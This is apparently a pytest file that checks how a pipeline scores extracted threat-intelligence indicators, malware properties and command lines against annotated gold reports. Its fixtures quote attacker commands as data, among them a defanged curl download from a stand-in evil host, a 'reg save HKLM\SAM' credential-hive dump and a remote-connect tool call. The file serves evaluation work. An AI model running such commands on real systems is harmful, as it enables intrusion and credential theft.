"""The rules of the pipeline against the optional annotations of the gold (#958, #974, #975)."""
import json
import os

import pytest

from evaluation import annotated_fields as af

TEXT = (
    "Nightbell is a backdoor used against banks.\n"
    "The victim's mail server at 45.77.10.5 was encrypted.\n"
    "The backdoor calls its command and control server at 91.200.14.8 every hour.\n"
    "Oldname is only a name here.\n"
)
COMMANDS = "It then runs:\ncurl -o a.exe hxxp://evil[.]example/a.exe\n"


def _ioc(value, role=None, kind="ipv4"):
    return {"type": kind, "value": value, **({"role": role} if role else {})}


def test_a_role_is_compared_only_where_it_is_annotated_and_readable():
    gold = {"iocs": [_ioc("45.77.10.5", "victim"), _ioc("91.200.14.8", "malicious"),
                     _ioc("91.200.14.8"), _ioc("5.5.5.5", "malicious")]}
    pairs, apart = af.role_counts(gold, TEXT)
    assert pairs == {("victim", "victim"): 1, ("malicious", "malicious"): 1}
    assert apart["absent"] == 1                 # read in a figure: neither right nor wrong


def test_a_value_on_a_list_is_counted_on_the_side_of_its_annotation():
    gold = {"iocs": [_ioc("8.8.8.8", "reference")]}
    _, apart = af.role_counts(gold, "The sample pings 8.8.8.8 first.")
    assert (apart["listed"], apart["malicious_listed"]) == (1, 0)


def test_a_wrong_reason_still_withholds_the_indicator():
    pairs = af.Counter({("victim", "reference"): 1, ("victim", "malicious"): 2, ("malicious", "victim"): 3,
                        ("malicious", "malicious"): 4})
    assert af.role_summary(pairs) == {"annotated": 10, "exact": 4, "not_malicious": 3, "held": 4, "held_right": 1,
                                      "malicious_held": 3}


@pytest.mark.parametrize("wanted, found, exact, partial", [
    (["reg save HKLM\\SAM\nC:\\s.reg /y"], ["reg save HKLM\\SAM C:\\s.reg /y"], 1, 0),   # the line break of the page
    (["r.exe -r 31.172.71[.]5:8008"], ["r.exe -r 31.172.71.5:8008"], 1, 0),             # defanged in the report
    (["node x.js --run 'bash /tmp/a.sh'"], ["bash /tmp/a.sh"], 0, 1),
    (["dir"], ["cmd /c dir"], 0, 0),                                                    # three letters prove nothing
    ([], ["cmd /c dir"], 0, 0),
])
def test_commands(wanted, found, exact, partial):
    got = af.artifact_counts(wanted, found)
    assert (got["annotated"], got["kept"], got["exact"], got["partial"]) == (len(wanted), len(found), exact, partial)


def test_the_lexicon_is_measured_on_the_entities_of_the_gold_and_leaves_the_settings(monkeypatch):
    monkeypatch.setenv("OBJECT_PROPERTIES", "false")
    monkeypatch.delenv("OBJECT_PROPERTY_MALWARE_TYPES", raising=False)
    gold = {"entities": [{"type": "malware", "value": "Nightbell"}, {"type": "malware", "value": "Oldname"},
                         {"type": "location", "value": "banks"}]}
    with af._rules_on():
        assert af.lexicon_properties(gold, TEXT) == {("nightbell", "malware_types"): {"backdoor"}}
    assert os.environ["OBJECT_PROPERTIES"] == "false" and "OBJECT_PROPERTY_MALWARE_TYPES" not in os.environ


def test_a_property_is_right_wrong_or_missing():
    counts = af.property_counts({("a", "malware_types"): {"wiper", "worm"}},
                                {("a", "malware_types"): {"wiper", "bot"}, ("b", "is_family"): {"false"}})
    assert counts["malware_types"] == {"right": 1, "wrong": 1, "missing": 1}
    assert counts["is_family"] == {"right": 0, "wrong": 1, "missing": 0}


def test_the_command_reads_the_annotations_and_leaves_out_the_rejected_ones(tmp_path, monkeypatch, capsys):
    monkeypatch.setattr(af, "_source_text", lambda doc, gold: TEXT + COMMANDS)
    monkeypatch.setenv("IOC_ROLE_FILTER", "false")          # a setting of the shell must not change the measure
    (tmp_path / "r1").mkdir()
    (tmp_path / "r1" / "gold.json").write_text(json.dumps({
        "iocs": [_ioc("45.77.10.5", "victim")], "entities": [{"type": "malware", "value": "Nightbell"}],
        "optional_fields": {"decisions": {"iocs|I0": "changed (person)", "types|E0": "accepted (person)"}}}))
    prop = {"kind": "properties", "doc": "r1", "entity": "Nightbell"}
    (tmp_path / "additions.json").write_text(json.dumps([
        {**prop, "decision": "accepted", "decided_by": "person",
         "values": {"property": "malware_types", "value": "backdoor"}},
        {**prop, "decision": "rejected", "values": {"property": "malware_types", "value": "worm"}},
        *({"kind": "artifacts", "doc": "r1", "decision": "bulk", "values": {"type": "command_line", "value": v}}
        for v in ("whoami", "curl -o a.exe hxxp://evil[.]example/a.exe"))]))
    assert af.main([str(tmp_path)]) == 0
    out = capsys.readouterr().out
    assert "1 reports; 2 of their annotated" in out
    assert "role: exact 1/1" in out and "right 1/1" in out
    assert "malware_types: precision 1/1 (1.00), recall 1/1 (1.00)" in out
    assert "command_line: precision 1/1 (1.00), recall 1/2 (0.50)" in out
    assert "Nightbell" not in out               # the report is quoted only with --json
